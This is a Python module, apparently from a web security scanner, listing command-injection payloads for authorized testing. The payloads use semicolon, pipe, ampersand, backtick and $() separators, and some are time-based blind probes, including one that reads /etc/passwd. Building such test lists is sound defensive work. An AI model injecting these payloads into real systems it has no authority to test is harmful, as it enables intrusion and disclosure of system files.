"""
Curated command injection payloads for authorized security testing.
Covers pipe, semicolon, ampersand, backtick, $(), and newline injection vectors.
Visually detectable outcomes: command output rendered in the response body.
"""

CMDI_PAYLOADS: list[str] = [
    # --- Semicolon separator ---
    "; whoami",
    "; id",
    "; uname -a",
    "; cat /etc/passwd",
    "; ls -la",
    "; echo vulnerable_cmdi",

    # --- Pipe separator ---
    "| whoami",
    "| id",
    "| uname -a",
    "| cat /etc/passwd",

    # --- Ampersand separator ---
    "& whoami",
    "&& whoami",
    "& echo vulnerable_cmdi",

    # --- Backtick substitution ---
    "`whoami`",
    "`id`",
    "`echo vulnerable_cmdi`",

    # --- $() substitution ---
    "$(whoami)",
    "$(id)",
    "$(echo vulnerable_cmdi)",

    # --- Time-based blind (observable via response delay) ---
    "; sleep 3",
    "| sleep 3",
]
